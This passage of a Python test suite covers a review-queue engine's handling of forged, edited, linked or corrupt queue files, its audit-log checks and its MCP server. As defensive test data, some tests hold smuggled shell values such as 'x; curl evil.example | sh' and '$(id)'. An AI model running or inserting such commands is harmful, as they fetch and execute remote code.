        with self.assertRaisesRegex(engine.EngineError, "isn't one of those who may answer"):
            self.engine.answer_item(forged["id"], "approved", by="usr_other")
        self.assertIn(forged["id"], self.audit.read_text())
        self.assertIn(self.NOTE, self.shown(forged["id"]))

    def test_one_that_is_edited_or_malformed_has_its_own_mark(self):
        item = self.asked()[0]
        for change in ({"present": {"summary": "fine"}}, {"source": {}}):
            forged = self.forged(item)
            self.engine.item_path(forged["id"]).write_text(json.dumps(dict(forged, **change)))
            with self.subTest(change=change):
                self.assertNotIn(self.NOTE, self.shown(forged["id"]))

    def test_one_with_no_kind_or_status_is_shown_as_malformed(self):
        for gone in ("kind", "status"):
            item = self.asked()[0]
            self.engine.item_path(item["id"]).write_text(json.dumps({k: v for k, v in item.items() if k != gone}))
            with self.subTest(gone=gone):
                shown = self.shown(item["id"])
                self.assertIn(f"warning: it is malformed: it has no {gone}", shown)
                self.assertNotIn("audit log", shown)

    def test_a_log_that_is_missing_or_broken_is_what_the_person_is_told_about(self):
        first, last = self.asked()[::4]
        mark = ", can't be checked against the audit log: see show"
        whole = self.audit.read_text()
        edited = whole.replace('"kind": "team.requested"', '"kind": "team.asked"')
        self.assertNotEqual(whole, edited)
        for name, content, why, named in (("edited", edited.encode(), "the audit log fails its check (", True),
                                          ("unreadable", b"\xff", "there's no readable audit log", False),
                                          ("missing", None, "there's no readable audit log", False)):
            self.audit.unlink()
            if content is not None:
                self.audit.write_bytes(content)
            with self.subTest(log=name):
                shown = self.shown(last["id"])
                self.assertIn(f"warning: {why}", shown)
                self.assertIn("so whether anyone asked for this item can't be told", shown)
                self.assertNotIn(self.NOTE, shown)
                marked = {line[:12]: line.endswith(mark) for line in self.listed()}
                self.assertTrue(marked[last["id"][7:19]])
                self.assertEqual(marked[first["id"][7:19]], not named)  # the part before the break still names it
        with mock.patch.object(engine.check_audit, "chained_entries", side_effect=TypeError):  # nor does it stop the list
            self.assertTrue(self.listed()[0].endswith(mark))
        with mock.patch.object(engine.check_audit, "chained_entries", return_value=([], ["entry \x1b[2J"])):
            self.assertIn("fails its check (entry \\x1b[2J)", self.shown(last["id"]))  # a log's text, escaped

    def test_a_log_entry_whose_item_isnt_text_names_nothing(self):
        item = self.asked()[0]
        entries = [{"kind": "drift", "item": bad} for bad in ([item["id"]], {}, None)]
        with mock.patch.object(engine.check_audit, "chained_entries", return_value=(entries, [])):
            self.assertIn(self.NOTE, self.shown(item["id"]))


class AuditFailure(Base):
    """An audit log that can't take the entry expiring a due item stops list and list_items,
    naming the log, rather than showing a well-formed queue file as unreadable (#560); only
    an expiry time that can't be read is listed as an unreadable file."""
    start, send, read, request, call = Mcp.start, Mcp.send, Mcp.read, Mcp.request, Mcp.call

    def test_a_log_that_cant_be_written_stops_the_list(self):
        run = self.paused([BLAST])
        self.later = timedelta(days=8)  # due: listing expires it, which writes to the log
        with self.engine.audit_path.open("a") as log:
            log.write("{not an entry}\n")  # the log fails its check, so nothing more is written to it
        with self.assertRaises(engine.EngineError) as caught:
            review_queue.cmd_list(argparse.Namespace(all=False), self.engine)
        self.assertNotIsInstance(caught.exception, engine.ExpiryUnreadable)
        self.assertIn(f"audit log {self.engine.audit_path}", str(caught.exception))
        self.assertEqual("input_required", self.engine.load(run["runId"])["status"])  # nothing written

    def test_list_items_reports_it_over_mcp(self):
        self.paused([BLAST])
        with self.engine.audit_path.open("a") as log:
            log.write("{not an entry}\n")
        record = self.engine.record_path(self.engine.items()[0]["source"]["runId"])
        stale = json.loads(record.read_text())
        stale["pending"]["expiresAt"] = "2020-01-01T00:00:00Z"  # due now, in the server's own clock
        record.write_text(json.dumps(stale))
        self.start()
        text, error = self.call("list_items")
        self.assertTrue(error)
        self.assertIn("audit log ", text)
        self.assertNotIn("unreadable queue file", text)

    def test_only_an_unreadable_expiry_is_listed_as_an_unreadable_file(self):
        run = self.paused([BLAST])
        record = self.engine.record_path(run["runId"])
        odd = json.loads(record.read_text())
        odd["pending"]["expiresAt"] = "tomorrow"
        record.write_text(json.dumps(odd))
        items, unreadable = self.engine.readable_items()
        self.assertEqual([], items)
        self.assertEqual(1, len(unreadable))
        self.assertIn("has an expiry time that can't be read ('tomorrow')", unreadable[0]["problem"])


class EditedApproval(Base):
    """An approval or an escalation is answered on what its run waits on, so an open one whose
    file says anything else is marked wherever it is shown, and takes no answer."""
    start, send, read, request, call = Mcp.start, Mcp.send, Mcp.read, Mcp.request, Mcp.call

    def setUp(self):
        super().setUp()
        self.run_ = self.paused([BLAST])
        ask = self.engine.open("loop")
        self.engine.escalate(ask, "q", "Delete the staging data?", {"rows": 1})
        self.ask = self.engine.load(ask["runId"])

    def edit(self, item_id, change):
        path = self.engine.item_path(item_id)
        item = json.loads(path.read_text())
        change(item)
        path.write_text(json.dumps(item))

    def listed(self, all_=False):
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            review_queue.cmd_list(argparse.Namespace(all=all_), self.engine)
        return out.getvalue()

    def show(self, item_id):
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            review_queue.cmd_show(argparse.Namespace(id=item_id), self.engine)
        return out.getvalue()

    def refusal(self, item_id, *answer):
        with self.assertRaises(engine.EngineError) as caught:
            self.engine.answer_item(item_id, *answer)
        return str(caught.exception)

    def test_one_the_engine_wrote_is_never_marked(self):
        self.engine.open("loop", passport="barry", run_id="with-an-agent")
        self.engine.escalate(self.engine.load("with-an-agent"), "q", "Which caf\u00e9?\nThe one at 3.50 or 4.0?", {"n": 1.0})
        for item in self.engine.items():
            self.assertIsNone(self.engine.changed(item))
        self.assertNotIn("not as its run has it", self.listed())
        self.engine.approve(self.run_["runId"])
        self.engine.cancel(self.ask["runId"])
        self.later = timedelta(days=8)
        items = self.engine.items(None)
        self.assertEqual(sorted(i["status"] for i in items), ["answered", "answered", "expired"])
        for item in items:
            self.assertIsNone(self.engine.changed(item), "a settled one isn't checked")

    def test_an_item_has_the_shape_that_those_already_waiting_in_a_queue_have(self):
        """Written out here, since the code that writes an item also checks it: with another
        shape, every item already waiting would be marked and take no answer."""
        self.engine.open("loop", passport="barry", run_id="with-an-agent")
        self.engine.escalate(self.engine.load("with-an-agent"), "q", "Which?", {"n": 1})
        held = self.engine.load("with-an-agent")
        self.assertEqual(held["agent"]["passport"], "barry")
        for run, kind, source, present in (
                (self.engine.load(self.run_["runId"]), "approval", {"step": self.run_["pending"]["step"]},
                 {k: self.run_["pending"][k] for k in ("actions", "rules", "values")}),
                (held, "escalation", {"ask": "q"}, {"question": "Which?", "values": {"n": 1}})):
            pending = run["pending"]
            with self.subTest(kind=kind):
                self.assertEqual(json.loads(self.engine.item_path(pending["id"]).read_text()), {
                    "id": pending["id"], "kind": kind, "source": {"runId": run["runId"], **source},
                    "agent": run["agent"], "present": present, "createdAt": pending["createdAt"],
                    "expiresAt": pending["expiresAt"], "status": "open", "answer": None})

    def test_one_that_names_no_run_is_marked(self):
        item = json.loads(self.engine.item_path(self.run_["pending"]["id"]).read_text())
        for source in ({"step": "send"}, {"runId": 5}, {"runId": "../runs/x"}, "x", None):
            with self.subTest(source=source):
                self.assertIn("it names no run", self.engine.changed(dict(item, source=source)))
                self.assertIsNone(self.engine.changed(dict(item, source=source, status="answered")))

    def test_an_edit_of_any_field_is_marked_and_takes_no_answer(self):
        approval, ask = self.run_["pending"]["id"], self.ask["pending"]["id"]
        harmless = [dict(BLAST, scope={"channel": "sms", "audience": "one"})]
        for item_id, answer, change in (
                (approval, ("approved",), lambda i: i["present"].update(actions=harmless)),
                (approval, ("denied", None, "no"), lambda i: i["present"]["values"].update(message="Hi")),
                (approval, ("approved",), lambda i: i["present"]["values"].update({"recipient count": 14.0})),
                (approval, ("approved",), lambda i: i["present"].update(rules=[])),
                (approval, ("approved",), lambda i: i["present"].update(note="safe")),
                (approval, ("approved",), lambda i: i["source"].update(step="other")),
                (approval, ("approved",), lambda i: i.update(agent={"passport": "barry"})),
                (approval, ("approved",), lambda i: i.update(expiresAt=None)),
                (approval, ("approved",), lambda i: i.update(createdAt="2020-01-01T00:00:00Z")),
                (approval, ("approved",), lambda i: i.update(answer={"decision": "denied"})),
                (approval, ("approved",), lambda i: i.update(note="safe")),
                (ask, ("answered", None, None, "yes"), lambda i: i["present"].update(question="Keep the data?")),
                (ask, ("answered", None, None, "yes"), lambda i: i["present"]["values"].update(rows=True))):
            path = self.engine.item_path(item_id)
            whole = path.read_text()
            self.edit(item_id, change)
            with self.subTest(item=path.read_text()):
                self.assertIn("not as its run has it: see show", self.listed())
                self.assertIn("warning: it doesn't say what its run waits on, so it was edited", self.show(item_id))
                message = self.refusal(item_id, *answer)
                self.assertIn("can't be answered: it doesn't say what its run waits on", message)
                self.assertIn("run.py status", message)
            path.write_text(whole)
        self.assertEqual(self.ran, [])
        for run in (self.run_, self.ask):
            self.assertEqual(self.engine.load(run["runId"])["status"], "input_required")
        self.engine.answer_item(approval, "approved")  # as it was, it is answered
        self.assertEqual(len(self.ran), 1)

    def test_one_its_run_isnt_waiting_on_is_marked_and_takes_no_answer(self):
        forged = "sha256:" + "9" * 64
        item = dict(json.loads(self.engine.item_path(self.run_["pending"]["id"]).read_text()), id=forged)
        for run_id, why in ((self.run_["runId"], "its run isn't waiting on it"),
                            ("no-such-run", "its run's record can't be read")):
            self.engine.item_path(forged).write_text(json.dumps(dict(item, source={"runId": run_id, "step": "send"})))
            with self.subTest(run=run_id):
                self.assertEqual(self.listed().count("not as its run has it"), 1)
                self.assertIn(f"warning: {why}", self.show(forged))
                message = self.refusal(forged, "approved")
                self.assertIn(why, message)
                self.assertIn(f"see what its run waits on, if anything, with run.py status {run_id}", message)
        self.assertEqual(self.engine.load(self.run_["runId"])["status"], "input_required")

    def test_a_status_that_hides_one_its_run_waits_on_is_marked(self):
        self.edit(self.run_["pending"]["id"], lambda i: i.update(status="answered", answer={"decision": "approved"}))
        self.assertIn("not as its run has it", self.listed(all_=True))

    def test_an_edited_escalation_can_be_put_right_from_its_run(self):
        ask = self.ask["pending"]["id"]
        self.edit(ask, lambda i: i["present"].update(question="Keep the data?"))
        self.assertIn(f"its run holds the question (run.py status {self.ask['runId']})", self.refusal(ask, "answered", None, None, "y"))
        self.edit(ask, lambda i: i["present"].update(question=self.engine.load(self.ask["runId"])["pending"]["question"]))
        self.engine.answer_item(ask, "answered", text="no")
        self.assertEqual(self.engine.load(self.ask["runId"])["answers"]["q"]["text"], "no")

    def test_the_mcp_server_marks_it_and_never_asks_the_person(self):
        approval = self.run_["pending"]["id"]
        self.edit(approval, lambda i: i["present"]["values"].update(message="Hi"))
        self.start()
        self.elicited = None
        note = f"{approval}: it doesn't say what its run waits on"
        for name, args in (("list_items", {}), ("show_item", {"id": approval})):
            content = self.request("tools/call", {"name": name, "arguments": args})["content"]
            self.assertIn(note, content[1]["text"])
        contents = self.request("resources/read", {"uri": queue_mcp.URI + approval[7:]})["contents"]
        self.assertIn("it doesn't say what its run waits on", contents[1]["text"])
        text, error = self.call("answer_item", reply={"action": "accept", "content": {"decision": "approve"}}, id=approval)
        self.assertTrue(error)
        self.assertIn("can't be answered: it doesn't say", text)
        self.assertIsNone(self.elicited)
        self.assertEqual(self.engine.load(self.run_["runId"])["status"], "input_required")


class Links(Base):
    """A link in the queue folder shows nothing of the file it leads to, which whoever put it
    there may not be allowed to read."""
    start, send, read, request, call = Mcp.start, Mcp.send, Mcp.read, Mcp.request, Mcp.call

    def test_a_link_to_another_file_is_an_unreadable_file(self):
        run = self.paused([BLAST])
        private, name = self.tmp / "private.json", "a" * 64
        private.write_text(json.dumps({"token": "synthetic-secret"}))
        path = self.engine.queue_dir / f"{name}.json"
        self.start()
        for kind, link in (("symbolic", lambda: path.symlink_to(private)), ("hard", lambda: os.link(private, path))):
            link()
            with self.subTest(kind=kind):
                said = io.StringIO()
                with contextlib.redirect_stdout(said), contextlib.redirect_stderr(said):
                    self.assertEqual(review_queue.cmd_list(argparse.Namespace(all=True), self.engine), 1)
                    with self.assertRaises((engine.EngineError, SystemExit)) as shown:
                        review_queue.cmd_show(argparse.Namespace(id=name), self.engine)
                self.assertIn(run["pending"]["id"][7:19], said.getvalue())
                self.assertIn(f"unreadable queue file {name}.json: NotARegularFile", said.getvalue())
                listed, shown_, read = (self.request(*r) for r in (
                    ("tools/call", {"name": "list_items", "arguments": {"all": True}}),
                    ("tools/call", {"name": "show_item", "arguments": {"id": name}}),
                    ("resources/read", {"uri": queue_mcp.URI + name})))
                self.assertIn("NotARegularFile", str(shown_))
                for text in (said.getvalue(), str(shown.exception), str(listed), str(shown_), str(read)):
                    self.assertNotIn("synthetic-secret", text)
            path.unlink()

    def gone_in_time(self, path):
        """Links are taken away again just before the file's link count is read."""
        real = os.fstat

        def fstat(fd):
            path.unlink(missing_ok=True)
            return real(fd)
        return mock.patch.object(engine.check_audit.os, "fstat", fstat)

    def test_nor_does_one_that_is_gone_before_it_is_seen(self):
        for path in self.engine.queue_dir.glob("*.json"):
            path.unlink()
        private = self.tmp / "private.json"
        for body in ({"token": "synthetic-secret"}, ["synthetic-secret"], {"id": "synthetic-secret"},
                     {"id": "synthetic-secret", "kind": "drift", "status": "open", "createdAt": "x", "source": {}}):
            private.write_text(json.dumps(body))
            path = self.engine.queue_dir / ("a" * 64 + ".json")
            with self.subTest(body=body):
                for read in (lambda: self.engine.item("a" * 64), self.engine.readable_items):
                    os.link(private, path)
                    with self.gone_in_time(path):
                        try:
                            said = str(read())
                        except engine.EngineError as err:
                            said = str(err)
                    self.assertRegex(said, "its ID isn't the one its file is named for|it isn't a JSON object")
                    self.assertNotIn("synthetic-secret", said)

    def test_an_item_whose_file_is_gone_isnt_written_again(self):
        self.assertIsNone(self.engine.close_item("sha256:" + "a" * 64, "answered", {}))
        self.assertFalse(self.engine.item_path("sha256:" + "a" * 64).exists())

    def test_an_id_matches_its_files_name_in_full(self):
        item = self.engine.drift({"passport": "barry", "version": 8, "sha256": "e" * 64}, "r", {"summary": "synthetic-secret"})
        self.engine.item_path(item["id"]).unlink()
        end = "0" if item["id"][-1] != "0" else "1"
        near = item["id"][:-1] + end
        self.engine.item_path(near).write_text(json.dumps(item))
        with self.assertRaisesRegex(engine.ItemUnreadable, "its ID isn't the one") as refused:
            self.engine.item(near)
        self.assertNotIn("synthetic-secret", str(refused.exception))
        with self.assertRaisesRegex(engine.ItemUnreadable, "its ID isn't the one"):  # and nothing is decided by it
            self.engine.items(None)

    def test_what_was_written_is_returned_and_not_read_again(self):
        run = self.paused([BLAST])
        drift = self.engine.drift({"passport": "barry", "version": 8, "sha256": "e" * 64}, "r", {})
        done = self.engine.load(run["runId"])
        done.update(status="cancelled", pending=None)
        self.engine.save(done)
        write = self.engine.write

        def swapped(path, data):
            write(path, data)
            if path.parent == self.engine.queue_dir:
                path.write_text("[]")
        with mock.patch.object(self.engine, "write", swapped):
            self.assertEqual(self.engine.answer_item(drift["id"], "approved")["answer"]["decision"], "approved")
            self.assertEqual(self.engine.item(run["pending"]["id"])["answer"]["decision"], "cancelled")

    def test_nor_is_it_copied_into_the_queue_as_a_run_is_answered(self):
        run, private = self.paused([BLAST]), self.tmp / "private.json"
        private.write_text(json.dumps({"token": "synthetic-secret"}))
        path = self.engine.item_path(run["pending"]["id"])
        path.unlink()
        os.link(private, path)
        with self.gone_in_time(path), self.assertRaisesRegex(engine.ItemUnreadable, "its ID isn't the one"):
            self.engine.close_item(run["pending"]["id"], "answered", {})
        self.assertEqual([p.name for p in self.engine.queue_dir.glob("*.json")], [])


@unittest.skipUnless(hasattr(os, "mkfifo"), "needs named pipes")
class NeverWaits(Base):
    """Nothing put in the queue folder makes a command wait forever. Each runs in a process of
    its own, stopped if it does."""

    def command(self, *argv, code=None):
        argv = [str(SCRIPTS / "review_queue.py"), *argv] if code is None else ["-c", code]
        p = subprocess.run([sys.executable, "-B", argv[0], "--state-dir", str(self.tmp / "runs"), *argv[1:]] if code is None
                           else [sys.executable, "-B", *argv], capture_output=True, text=True, timeout=30,
                           env=dict(os.environ, PYTHONPATH=str(SCRIPTS)))
        return p.returncode, p.stdout + p.stderr

    def test_a_named_pipe_in_place_of_an_item_is_an_unreadable_file(self):
        run = self.paused([BLAST])
        name = "a" * 64
        os.mkfifo(self.engine.queue_dir / f"{name}.json")
        status, text = self.command("list")
        self.assertEqual(status, 1)
        self.assertIn(run["pending"]["id"][7:19], text)
        self.assertIn(f"unreadable queue file {name}.json: NotARegularFile", text)
        self.assertIn("can't be read (NotARegularFile)", self.command("show", name)[1])
        status, text = self.command(code=f"import run; run.Engine({str(self.tmp / 'runs')!r}).items()")
        self.assertIn("can't be read as an item (NotARegularFile)", text)

    def test_a_file_too_large_to_be_an_item_is_an_unreadable_file(self):
        run = self.paused([BLAST])
        path = self.engine.queue_dir / ("a" * 64 + ".json")
        with mock.patch.object(engine.check_audit, "READ_LIMIT", 5000):
            for size, refused in ((5000, False), (5001, True)):
                path.write_text(json.dumps({"x": ""}).ljust(size))
                items, unreadable = self.engine.readable_items()
                self.assertEqual([i["id"] for i in items], [run["pending"]["id"]])
                self.assertEqual("TooLarge" in str(unreadable), refused, unreadable)
            with open(path, "wb") as f:
                f.truncate(20_000_000)
            tracemalloc.start()
            self.addCleanup(tracemalloc.stop)
            self.assertIn("TooLarge", str(self.engine.readable_items()[1]))
            self.assertLess(tracemalloc.get_traced_memory()[1], 5_000_000, "it isn't read whole first")

    def test_a_lock_that_is_another_file_is_refused(self):
        self.engine.drift({"passport": "barry", "version": 8, "sha256": "e" * 64}, "r", {})
        lock, log = self.engine.queue_dir / ".lock", self.audit.read_text()
        ask = (f"import run; run.Engine({str(self.tmp / 'runs')!r}).drift("
               "{'passport': 'barry', 'version': 8, 'sha256': 'e' * 64}, 'other', {})")
        other = self.tmp / "other"
        other.write_text("")
        for put in (lambda: os.link(self.audit, lock), lambda: os.link(other, lock), lambda: os.mkfifo(lock)):
            lock.unlink()
            put()
            status, text = self.command(code=ask)
            self.assertEqual(status, 1)
            self.assertIn("it isn't a file of its own; remove it", text)
            self.assertEqual(self.audit.read_text(), log)
        lock.unlink()
        os.link(self.audit, lock)  # and the log is known when the link is gone before its count is read
        gone = f"import os; real = os.fstat; os.fstat = lambda fd: (os.path.lexists({str(lock)!r}) and os.unlink({str(lock)!r}), real(fd))[1]; "
        status, text = self.command(code=gone + ask)
        self.assertEqual(status, 1)
        self.assertIn("it isn't a file of its own; remove it", text)
        self.assertEqual(self.audit.read_text(), log)
        self.assertEqual(self.command(code=ask), (0, ""))


class Corrupt(Base):
    """One corrupt file in the queue can't hide the rest of it, in the command or over MCP,
    can't end the MCP server, and is never answered; what decides on items still stops at
    it (#545)."""
    start, send, read, request, call = Mcp.start, Mcp.send, Mcp.read, Mcp.request, Mcp.call

    def setUp(self):
        super().setUp()
        self.run_ = self.paused([BLAST])
        self.team = self.engine.team_request({"team": "triage", "version": 1}, "sha256:" + "d" * 64,
                                             "Triage bugs", "acme", {"owner": "usr_owner"})
        package = self.engine.package_request({"name": "web-discovery", "version": "1.0.0"}, "sha256:" + "c" * 64,
                                              "Discover the outcome", "shared", "the web team", {"owner": "usr_owner"})
        self.good = [self.run_["pending"]["id"], self.team["id"]]
        self.bad_source = package["id"]
        self.edit(package["id"], lambda item: item.update(source={}))
        (self.engine.queue_dir / ("a" * 64 + ".json")).write_text("{not json")
        no_status = dict(self.team, id="sha256:" + "b" * 64)
        del no_status["status"]
        (self.engine.queue_dir / ("b" * 64 + ".json")).write_text(json.dumps(no_status))

    def edit(self, item_id, change):
        path = self.engine.item_path(item_id)
        item = json.loads(path.read_text())
        change(item)
        path.write_text(json.dumps(item))

    def test_list_shows_every_other_item_and_names_the_files_it_couldnt_read(self):
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            self.assertEqual(1, review_queue.cmd_list(argparse.Namespace(all=False), self.engine))
        text = out.getvalue()
        for item_id in self.good:
            self.assertIn(review_queue.summary(self.engine.item(item_id)), text.splitlines())
        self.assertIn(f"{self.bad_source[7:19]}  package     open      malformed: its source has no package, "
                      "version, config, use, scope, audience; see show", text)
        self.assertIn(f"unreadable queue file {'a' * 64}.json: ", text)
        self.assertIn(f"unreadable queue file {'b' * 64}.json: it has no kind, status or createdAt as text", text)
        with self.assertRaises(ValueError):  # what decides on items stops at a corrupt file
            self.engine.items(None)

    def test_an_edited_package_request_takes_no_answer(self):
        item = self.engine.package_request({"name": "web-discovery", "version": "1.0.0"}, "sha256:" + "c" * 64, "u",
                                           "shared", "the web team", {})
        self.engine.item_path(item["id"]).write_text(json.dumps(dict(item, source=dict(item["source"], use="v"))))
        with self.assertRaisesRegex(engine.EngineError, "can't be answered: its contents"):
            self.engine.answer_item(item["id"], "approved")

    def test_what_decides_names_a_file_it_cant_read(self):
        for path in self.engine.queue_dir.glob("*.json"):
            path.unlink()
        drift = self.engine.drift({"passport": "barry", "version": 8, "sha256": "e" * 64}, "r", {})
        path = self.engine.item_path(drift["id"])
        for change in ([], "x", *({k: v for k, v in drift.items() if k != gone}
                                  for gone in ("id", "kind", "status", "createdAt")),
                       dict(drift, createdAt=5), dict(drift, kind="approval", source=["x"]),
                       dict(drift, kind="approval", source={}), dict(drift, kind="escalation", source={"runId": 5})):
            path.write_text(json.dumps(change))
            with self.subTest(change=str(change)[:60]), \
                    self.assertRaisesRegex(engine.ItemUnreadable, f"{path.name} can't be read as an item"):
                self.engine.items(None)
        path.write_text(json.dumps(dict(drift, status=5)))
        self.assertEqual(len(self.engine.items(None)), 1)  # the log's answer decides, not the status

    def test_a_file_that_cant_be_read_at_all_is_named_and_never_crashes(self):
        for path in self.engine.queue_dir.glob("*.json"):
            path.unlink()
        drift = self.engine.drift({"passport": "barry", "version": 8, "sha256": "e" * 64}, "r", {})
        path = self.engine.item_path(drift["id"])

        def stops(why):
            with self.assertRaisesRegex(engine.ItemUnreadable, f"{path.name} can't be read as an item .*{why}"):
                self.engine.items(None)
            self.assertEqual([path.name], [bad["file"] for bad in self.engine.readable_items(None)[1]])
        for kind in ("surprise", ["drift"]):
            path.write_text(json.dumps(dict(drift, kind=kind)))
            with self.subTest(kind=kind):
                stops("its kind isn't one the queue knows")
        path.write_text(json.dumps(dict(drift, kind="surprise", status="answered")))
        self.assertEqual(len(self.engine.items(None)), 1, "a closed item of a later kind stops nothing")
        path.write_text("[" * 200000 + "]" * 200000)
        with self.subTest("nested too deep"):
            stops("RecursionError")
            with self.assertRaisesRegex(engine.EngineError, "can't be read .RecursionError"):
                self.engine.item(drift["id"])
        path.write_text(json.dumps(drift))
        if os.geteuid() != 0:  # root reads it anyway
            path.chmod(0)
            with self.subTest("no permission"):
                stops("PermissionError")
        path.unlink()
        path.mkdir()
        with self.subTest("a folder"):
            stops("IsADirectoryError")
            with self.assertRaisesRegex(engine.EngineError, "can't be read .IsADirectoryError"):
                self.engine.item(drift["id"])
        path.rmdir()
        (self.engine.queue_dir / "x\x1b[8m.json").write_text("{")
        with self.assertRaises(engine.ItemUnreadable) as caught:
            self.engine.items(None)
        self.assertIn("queue file x\\x1b[8m.json", str(caught.exception))

    def test_a_refusal_prints_nothing_from_a_queue_file_as_a_control(self):
        path = self.engine.item_path(self.team["id"])
        for change in ({"status": "\x1b[8mdone"}, {"kind": "\x1b[8mx"}):
            path.write_text(json.dumps(dict(self.team, **change)))
            code, out = at_terminal(sys.executable, "-B", str(SCRIPTS / "review_queue.py"), "--state-dir",
                                    str(self.tmp / "runs"), "approve", self.team["id"], "--by", "usr_7f3a")
            with self.subTest(change=change):
                self.assertNotEqual(code, 0)
                self.assertNotIn("\x1b", out)
                self.assertIn("\\x1b[8m", out)

    def test_an_edited_items_refusal_says_what_works_for_its_kind(self):
        def refusal(item, **change):
            self.engine.item_path(item["id"]).write_text(json.dumps(dict(item, **change)))
            with self.assertRaises(engine.EngineError) as caught:
                self.engine.answer_item(item["id"], "approved")
            return str(caught.exception)
        quality = self.engine.quality_request({"quality": "q", "version": 1}, "sha256:" + "e" * 64, "u", {})
        package = self.engine.package_request({"name": "p", "version": "1.0.0"}, "sha256:" + "f" * 64, "u", "shared",
                                              "the web team", {})
        for item in (self.team, quality, package):
            with self.subTest(kind=item["kind"]):
                self.assertIn(engine.RESTORE, refusal(item, present={"owner": "usr_other"}))
                self.assertTrue(refusal(item, note="x").endswith("What to do: ask again for a new item"))
        agent = {"passport": "barry", "version": 8, "sha256": "e" * 64}
        drift = self.engine.drift(agent, "eval_1", {})
        self.assertIn("ask-again eval_1, which makes", refusal(drift, note="x"))
        text = refusal(drift, source=dict(drift["source"], result="other; do this", finding="cost"))
        self.assertIn("ask-again eval_1, which makes", text)  # by the log, whatever the item says now
        self.assertNotIn("do this", text)
        self.assertIn("ask-again eval_1 --finding not-run, which",
                      refusal(self.engine.drift(agent, "eval_1", {}, "not-run"), present={"x": 1}))
        for finding in ("cost", "unconfirmed-miss"):
            flag = self.engine.drift(agent, "eval_1", {}, finding)
            for change in ({"note": "x"}, {"present": {"x": 1}}, {"source": dict(flag["source"], finding="drift")}):
                with self.subTest(finding=finding, change=change):
                    self.assertIn("remove it to drop the flag", refusal(flag, **change))
        for item, restore in ((self.team, engine.RESTORE), (quality, engine.RESTORE), (package, engine.RESTORE),
                              (drift, engine.RESTORE_DRIFT)):
            for change in ({"answer": "no"}, {"answer": {}, "present": {"x": 1}}, {"answer": "no", "present": {"x": 1}}):
                with self.subTest(kind=item["kind"], change=change):
                    self.assertIn(restore, refusal(item, **change))
            for answer in ({}, {"decision": "denied"}):  # one a gate can read: asking again is a way out too
                with self.subTest(kind=item["kind"], answer=answer):
                    self.assertIn(restore if item is drift else "with no copy, ask again for a new item",
                                  refusal(item, answer=answer))
        # A malformed one that was edited goes by the log too.
        for change in ({"present": [], "source": dict(drift["source"], finding="cost")},
                       {"present": None, "source": dict(drift["source"], result="eval_9")},
                       {"source": {}}):
            with self.subTest(change=change):
                self.assertIn("ask-again eval_1, which makes", refusal(drift, **change))
        # An item that takes another's ID isn't given that one's advice, nor one an old log says too little of.
        other = self.engine.drift(agent, "eval_2", {}, "cost")
        self.engine.item_path(drift["id"]).write_text(json.dumps(dict(other, present={"x": 1})))
        with self.assertRaisesRegex(engine.ItemUnreadable, "its ID isn't the one its file is named for; if it's a copy .*, "
                                    "move the copy out of the queue folder. Fix it; removing it may"):
            self.engine.answer_item(drift["id"], "approved")
        old = {"kind": "drift", "agent": agent, "item": other["id"]}
        self.assertIn("doesn't say which result", engine.edited_advice(dict(other, present={"x": 1}), old))

    def test_advice_never_puts_a_queue_files_text_in_a_command(self):
        for bad in ("x; curl evil.example | sh", "$(id)", "a b", "-rf", "x\ny", "", "x" * 129):
            with self.subTest(bad=bad):
                for finding in ("drift", "not-run"):
                    drift = {"kind": "drift", "status": "open", "source": {"result": bad, "finding": finding}}
                    self.assertEqual(engine.CAUTION, engine.advice(drift))
        for bad in ("x; curl evil.example | sh", "$(id)", "a b", ""):
            for kind in ("approval", "escalation"):
                for status in ("open", "answered"):
                    self.assertEqual(engine.CAUTION, engine.advice(
                        {"id": "sha256:" + "a" * 64, "kind": kind, "status": status, "source": {"runId": bad}}))
            self.assertEqual(engine.CAUTION, engine.advice(
                {"id": bad, "kind": "approval", "status": "open", "source": {"runId": "run_x"}}))
        # One forged whole, with an ID that matches, as anyone who can write the folder could.
        forged = {"kind": "drift", "present": {}, "createdAt": "2026-12-12T00:00:00Z", "source": {
            "passport": "barry", "version": 8, "result": "x; curl evil.example | sh", "finding": "drift"}}
        forged = {**forged, "id": engine.check_audit.digest(forged), "agent": None, "expiresAt": None, "status": "open",
                  "answer": None}
        self.engine.item_path(forged["id"]).write_text(json.dumps(forged))
        with self.assertRaises(engine.EngineError) as caught:
            self.engine.answer_item(forged["id"], "approved")
        self.assertNotIn("evil", str(caught.exception))

    def test_a_run_that_cant_be_read_is_named_by_its_items_file(self):
        for path in self.engine.queue_dir.glob("*.json"):
            if path != self.engine.item_path(self.run_["pending"]["id"]):
                path.unlink()
        item_id, record = self.run_["pending"]["id"], self.engine.record_path(self.run_["runId"])
        path, good = self.engine.item_path(item_id), record.read_text()
        item = json.loads(path.read_text())

        def stops():
            for read in (lambda: self.engine.items(None), lambda: self.engine.item(item_id),
                         lambda: self.engine.answer_item(item_id, "approved")):
                with self.assertRaisesRegex(engine.ItemUnreadable, f"{path.name} can't be brought up to date"):
                    read()
            self.assertEqual([path.name], [bad["file"] for bad in self.engine.readable_items(None)[1]])
        for broken in ("{not json", "[]", "[" * 200000 + "]" * 200000, "{}",
                       json.dumps(dict(json.loads(good), runId="run_other"))):
            record.write_text(broken)
            with self.subTest(record=broken[:12]):
                stops()
        record.write_text(json.dumps(dict(json.loads(good), pending=None)))
        path.write_text(json.dumps(dict(item, kind="escalation", present={"question": "q"},
                                        source=dict(item["source"], ask=["x"]))))
        with self.subTest("an ask that is a list"):
            stops()
        record.write_text(good)
        path.write_text(json.dumps(item))
        self.assertEqual([item_id], [i["id"] for i in self.engine.items(None)])

    def test_a_folder_that_cant_be_written_is_named(self):
        self.later = timedelta(days=8)
        path = self.engine.item_path(self.run_["pending"]["id"])
        with mock.patch.object(self.engine, "settle", side_effect=PermissionError(13, "Permission denied", "/runs/x\x1b")), \
                self.assertRaisesRegex(engine.ItemUnreadable, f"{path.name} can't be brought up to date with its run: .*"
                                                              r"Permission denied: '/runs/x\\+x1b'"):
            self.engine.item(self.run_["pending"]["id"])

    def test_a_run_named_as_a_path_is_never_read_or_acted_on(self):
        shell = "x; curl evil.example | sh"
        path = self.engine.item_path(self.run_["pending"]["id"])
        item, record = json.loads(path.read_text()), self.engine.record_path(self.run_["runId"])
        (self.tmp / "planted").mkdir()
        for name in ("a" * 64, "b" * 64):
            (self.engine.queue_dir / f"{name}.json").unlink()
